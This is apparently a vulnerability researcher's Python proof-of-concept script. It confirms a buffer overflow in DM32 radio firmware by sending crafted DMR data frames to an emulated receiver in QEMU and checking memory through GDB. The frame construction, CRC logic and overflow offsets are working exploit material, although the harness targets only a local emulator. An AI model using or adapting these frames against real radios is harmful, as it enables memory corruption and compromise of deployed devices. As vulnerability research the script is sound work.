#!/usr/bin/env python3
"""
F3 (mixed block rate write overflow) OTA reachability — DM32.01.01.049, QEMU RX shim.

Sends a confirmed Rate-1/2 session (nblocks=35) then injects one Rate-3/4 block
(type=8) as DBSN=34.  Vulnerable TSDK uses serial*18 as offset instead of serial*10:
    data[34 * 18] = data[612]  -> first byte PAST dmrDataPacket_t.data[612]

Proof strategy:
  1. Set Z0 bp at dmr.block
  2. Resume; send all frames (hdr + 34 r1/2 + 1 r3/4) via UDP
  3. Drain 35 bp fires (header + 34 blocks), resuming each
  4. Wait for the r3/4 block to fire
  5. Read memory via GDB (CPU halted) — if overflow: BUF+612 == 0xBB*18

PASS: GDB bp fires for r3/4 block AND BUF+612 contains marker bytes
PARTIAL: bp fires but memory not changed (rate mismatch blocks write in .049 TSDK)
FAIL: no blocks reach TSDK or no stop at all

Usage: python3 poc_mixed_rate_qemu.py
"""
import os, socket, struct, sys, time
from pathlib import Path

ROOT    = Path('/Users/kfinisterre/Desktop/PromiscRadioFoundary')
UWUROOT = Path('/Users/kfinisterre/Downloads/BaofengPromiscUwU')
sys.path.insert(0, str(ROOT / 'tools'))
sys.path.insert(0, str(ROOT / 'lib'))
sys.path.insert(0, str(UWUROOT / 'tools'))

for k, choices in (
    ('QEMU_BINARY', [UWUROOT/'build/emulator/qemu/build/qemu-system-cskyv2',
                     ROOT/'build/emulator/qemu/build/qemu-system-cskyv2']),
    ('QEMU_BIOS',   [UWUROOT/'build/emulator/qemu/pc-bios',
                     ROOT/'build/emulator/qemu/pc-bios']),
):
    if k not in os.environ:
        for p in choices:
            if p.exists():
                os.environ[k] = str(p); break
        else:
            sys.exit(k + ' not found')

from qemu_runtime import machine, freeport
from gdb_rsp import read_pc, read_mem
from dbg2_client import Dbg
from test_hardware_stock_matrix import ReliableLink
import dmr_fec as C
from dmr_packets import make_confirmed_block

IMAGE    = ROOT / 'build/release/debug-receivers/DM32.01.01.049-03107b6f600e/qemu/QEMU_ONLY_receiver.bin'
CODEPLUG = UWUROOT / 'build/release/standalone/fixtures/QEMU_ONLY_bench-codeplug.bin'

DMR_BLOCK    = 0x0302542c
BUF          = 0x0003c2b6
BUF_OVERFLOW = BUF + 612    # 0x3c51a — first byte past data[612]
DST_ID, SRC_ID, FREQ = 123, 1, 145_525_000
N_R12  = 34                 # 34 rate-1/2 blocks (DBSN 0..33)
MARKER = bytes([0xBB]) * 18


def _crc16(data):
    return C.crc16_ccitt(data, init=0x0000, mask=0x3333)


def _build_header(nblocks):
    h = bytearray(10)
    h[0] = (1 << 7) | (1 << 6) | 0b0011   # GI | A | DPF=3 (confirmed)
    h[1] = (3 & 0xF) << 4                   # SAP=3
    h[2:5] = DST_ID.to_bytes(3, 'big')
    h[5:8] = SRC_ID.to_bytes(3, 'big')
    h[8] = (1 << 7) | (nblocks & 0x7F)      # first_try | nblocks
    h[9] = 0                                  # sendSeq=0, padOctets=0
    crc = _crc16(bytes(h))
    return bytes(h) + bytes([(crc >> 8) & 0xFF, crc & 0xFF])


def _dmr2(ftype, payload):
    return (b'DMR2' + struct.pack('>I', FREQ)
            + bytes([1, 0, ftype, len(payload)]) + payload.ljust(24, b'\x00'))


def _crc9(crc, bits):
    for d in bits:
        c8 = (crc >> 8) & 1
        crc = (crc << 1) & 0x1FF
        if c8 ^ d: crc ^= 0x059
    return crc


def _bits_msb(data, nbits):
    return [(data[i >> 3] >> (7 - (i & 7))) & 1 for i in range(nbits)]


def make_rate34_block(data18, dbsn):
    raw = _crc9(0, _bits_msb(data18, 144))
    raw = _crc9(raw, _bits_msb(bytes([(dbsn << 1) & 0xFF]), 7))
    crc = (raw ^ 0x1FF ^ 0xF0) & 0x1FF
    b0  = ((dbsn << 1) | (crc >> 8)) & 0xFF
    return bytes([b0, crc & 0xFF]) + data18   # 20 bytes


def wait_bp(c, timeout=5.0):
    c.sock.settimeout(timeout)
    try:
        stop = c.read_packet()
        pc_m = read_pc(c)
        pc = pc_m[0] if isinstance(pc_m, tuple) else pc_m
        return stop, pc
    except Exception:
        return None, None
    finally:
        c.sock.settimeout(20.0)


def resume(c):
    c.command('z0,' + format(DMR_BLOCK, 'x') + ',2')
    c.command('Z0,' + format(DMR_BLOCK, 'x') + ',2')
    c.send_packet('c')


def main():
    if not IMAGE.exists():
        sys.exit('Image not found: ' + str(IMAGE))

    nblocks_total = N_R12 + 1   # 35
    hdr_frame = _dmr2(6, _build_header(nblocks_total))
    r12_frames = [_dmr2(7, make_confirmed_block(bytes(10), dbsn)) for dbsn in range(N_R12)]
    r34_frame  = _dmr2(8, make_rate34_block(MARKER, N_R12))
    all_frames = [hdr_frame] + r12_frames + [r34_frame]   # 36 total

    print('[F3] Rate-3/4 overflow -> DM32.01.01.049 via QEMU RF link')
    print('  nblocks=' + str(nblocks_total) + '  r1/2=' + str(N_R12) + '  r3/4=1 (DBSN=' + str(N_R12) + ')')
    print('  BUF_OVERFLOW=0x' + format(BUF_OVERFLOW,'x') + '  marker=0xBB*18')
    print()

    dmr_port = freeport()
    with machine(IMAGE, Path('/tmp/poc_mixed_rate.log'), extra_env={
        'DM32_ADC_CH2': '0x2e0', 'DM32_SPINOR': str(CODEPLUG),
        'DM32_DMR_LINK_BIND': dmr_port, 'DM32_DMR_LINK_PEER': freeport(),
    }) as (c, serial):
        c.command('Z0,' + format(DMR_BLOCK, 'x') + ',2')
        c.send_packet('c')
        time.sleep(3)

        dbg = Dbg(ReliableLink('socket://127.0.0.1:' + str(serial), timeout=3, retries=2), chunk=32)
        # Read before memory via DBG2 (firmware running)
        before_words = dbg.readw(BUF_OVERFLOW, 6, width=4)
        before = bytes(before_words)
        print('  BUF+612 before: ' + before.hex())

        # Send ALL frames now — header + 34 r1/2 + 1 r3/4
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            for i, f in enumerate(all_frames):
                s.sendto(f, ('127.0.0.1', dmr_port))
                time.sleep(0.03)

        # Drain stops for header + 34 r1/2 blocks (expect 35 stops)
        # r3/4 is block #35 at DBSN=34 and fires the 36th stop
        stops_drained = 0
        for _ in range(N_R12 + 1):   # drain 35 stops (header + 34 blocks)
            stop, pc = wait_bp(c, timeout=3.0)
            if stop is None:
                break
            stops_drained += 1
            resume(c)

        print('  stops drained (hdr+r1/2): ' + str(stops_drained))
        if stops_drained == 0:
            print('FAIL -- no blocks reached TSDK')
            return 1

        # Wait for the r3/4 block stop
        stop, pc = wait_bp(c, timeout=5.0)
        if stop is None:
            print('PARTIAL -- r3/4 block bp never fired (block rejected or not delivered)')
            return 2

        print('  r3/4 bp stop: ' + repr(stop) + ' PC=0x' + format(pc, '08x'))

        # Read memory via GDB while CPU is halted at bp
        after = read_mem(c, BUF_OVERFLOW, 24)
        c.command('z0,' + format(DMR_BLOCK, 'x') + ',2')
        print('  BUF+612 after : ' + after.hex())
        print()

        if MARKER[:8] in after:
            print('PASS -- BUF+612 contains marker bytes: write-past-end confirmed in .049 TSDK')
            return 0
        else:
            print('PARTIAL -- r3/4 bp fired but marker not at BUF+612 (fix applied or different memcpy target)')
            return 2

if __name__ == '__main__':
    sys.exit(main())
